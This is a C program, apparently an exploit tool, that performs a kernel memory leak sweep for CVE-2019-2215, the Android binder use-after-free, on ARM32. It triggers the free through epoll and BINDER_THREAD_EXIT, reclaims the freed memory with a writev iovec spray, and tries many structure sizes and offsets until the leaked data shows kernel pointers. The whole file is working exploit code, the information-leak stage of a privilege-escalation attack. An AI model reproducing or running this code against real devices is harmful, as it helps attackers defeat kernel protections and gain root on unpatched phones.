#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <sys/epoll.h>
#include <sys/ioctl.h>
#include <sys/uio.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/types.h>
#include <poll.h>

#define BINDER_THREAD_EXIT 0x40046208ul
#define IOVEC_SIZE 8

static int epfd;
static int binder_fd;

static const unsigned bt_sizes[] = {
    0xc0, 0xc8, 0xd0, 0xd8, 0xe0, 0xe8, 0xf0, 0xf8,
    0x100, 0x108, 0x110, 0x118, 0x120, 0x128, 0x130, 0x138,
    0x140, 0x148, 0x150, 0x158, 0x160, 0x168, 0x170, 0x178, 0x180,
    0x188, 0x190, 0x198, 0x1a0, 0x1b0, 0x1c0, 0x1d0, 0x1e0
};
static const unsigned wait_offs[] = {
    0x28, 0x2c, 0x30, 0x34, 0x38, 0x3c, 0x40, 0x44, 0x48, 0x4c,
    0x50, 0x54, 0x58, 0x5c, 0x60, 0x64, 0x68, 0x6c, 0x70, 0x74,
    0x78, 0x7c, 0x80, 0x84, 0x88, 0x8c, 0x90, 0x94, 0x98, 0x9c,
    0xa0, 0xa4, 0xa8, 0xac, 0xb0, 0xb4, 0xb8, 0xbc, 0xc0
};

static int count_kptrs(const unsigned char *buf, size_t len)
{
    int n = 0;
    for (size_t i = 0; i + 4 <= len; i += 4) {
        unsigned int v;
        memcpy(&v, buf + i, 4);
        if (v >= 0xc0000000u && v < 0xe0000000u)
            n++;
    }
    return n;
}

static int try_leak(unsigned bt_sz, unsigned wq_off, unsigned char *out,
                    size_t out_len)
{
    unsigned iov_count = bt_sz / IOVEC_SIZE;
    unsigned wq_idx = wq_off / IOVEC_SIZE;

    if (iov_count < wq_idx + 4 || iov_count > 256)
        return -1;

    /* Use a FRESH binder fd each attempt so the previous thread state is
     * clean. Also a fresh epoll fd. */
    int bfd = open("/dev/binder", O_RDONLY);
    if (bfd < 0) return -1;
    int efd = epoll_create(8);
    if (efd < 0) { close(bfd); return -1; }

    struct epoll_event ev = { .events = EPOLLIN };
    /* Order matters for the real UAF: ADD first (registers the thread's
     * waitqueue with epoll), then EXIT (frees binder_thread). */
    if (epoll_ctl(efd, EPOLL_CTL_ADD, bfd, &ev) != 0) {
        close(efd); close(bfd); return -1;
    }

    struct iovec iov[256];
    memset(iov, 0, sizeof(iov));

    static char *dummy = NULL;
    if (!dummy) {
        dummy = mmap(NULL, 0x2000, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (dummy == MAP_FAILED) dummy = NULL;
    }
    if (!dummy) { close(efd); close(bfd); return -1; }
    memset(dummy, 0, 0x2000);

    int pfd[2];
    if (pipe(pfd) != 0) { close(efd); close(bfd); return -1; }
    (void)fcntl(pfd[0], F_SETPIPE_SZ, 0x1000);

    iov[wq_idx].iov_base = dummy;
    iov[wq_idx].iov_len = 0x1000;
    iov[wq_idx + 1].iov_base = (void *)0xDEADBEEF;
    iov[wq_idx + 1].iov_len = 0x1000;

    pid_t pid = fork();
    if (pid == 0) {
        prctl(PR_SET_PDEATHSIG, SIGKILL);
        usleep(100000);
        epoll_ctl(efd, EPOLL_CTL_DEL, bfd, &ev);
        char tmp[0x2000];
        (void)!read(pfd[0], tmp, 0x1000);
        close(pfd[1]);
        _exit(0);
    }
    if (pid < 0) { close(efd); close(bfd); return -1; }

    ioctl(bfd, BINDER_THREAD_EXIT, NULL);
    ssize_t b = writev(pfd[1], iov, (int)iov_count);
    (void)b;
    memset(out, 0, out_len);
    /* Use a poll timeout so we never hang forever. */
    struct pollfd pf = { .fd = pfd[0], .events = POLLIN };
    ssize_t r = -1;
    if (poll(&pf, 1, 800) > 0)
        r = read(pfd[0], out, out_len);
    kill(pid, SIGKILL);
    waitpid(pid, NULL, 0);
    close(pfd[0]);
    close(pfd[1]);
    close(efd);
    close(bfd);
    return (int)r;
}

int main(void)
{
    setbuf(stdout, NULL);
    signal(SIGPIPE, SIG_IGN);
    printf("[+] CVE-2019-2215 ARM32 leak sweep start\n");
    binder_fd = open("/dev/binder", O_RDONLY);
    if (binder_fd < 0) { perror("open binder"); return 1; }
    epfd = epoll_create(1000);
    close(binder_fd);
    close(epfd);

    unsigned char *leak = malloc(0x1000);
    unsigned char *leak2 = malloc(0x1000);
    if (!leak || !leak2) return 1;

    for (size_t s = 0; s < sizeof(bt_sizes)/sizeof(bt_sizes[0]); s++) {
        unsigned bt_sz = bt_sizes[s];
        for (size_t w = 0; w < sizeof(wait_offs)/sizeof(wait_offs[0]); w++) {
            unsigned wq_off = wait_offs[w];
            int r = try_leak(bt_sz, wq_off, leak, 0x1000);
            if (r <= 0) continue;
            int k1 = count_kptrs(leak, (size_t)r);
            if (k1 >= 3) {
                printf("[+] HIT bt_sz=0x%03x wq_off=0x%03x read=%d kptrs=%d\n",
                       bt_sz, wq_off, r, k1);
                for (int i = 0; i < (int)r && i < 256; i += 16) {
                    printf("%04x: ", i);
                    for (int j = 0; j < 16 && i + j < r; j++)
                        printf("%02x ", leak[i + j]);
                    printf("\n");
                }
                r = try_leak(bt_sz, wq_off, leak2, 0x1000);
                if (r > 0) {
                    int k2 = count_kptrs(leak2, (size_t)r);
                    printf("[+] confirm read=%d kptrs=%d\n", r, k2);
                    if (k2 >= 3)
                        printf("[+] CONFIRMED bt_sz=0x%03x wq_off=0x%03x\n",
                               bt_sz, wq_off);
                }
            }
        }
        printf("."); fflush(stdout);
    }
    printf("\n[done]\n");
    return 0;
}
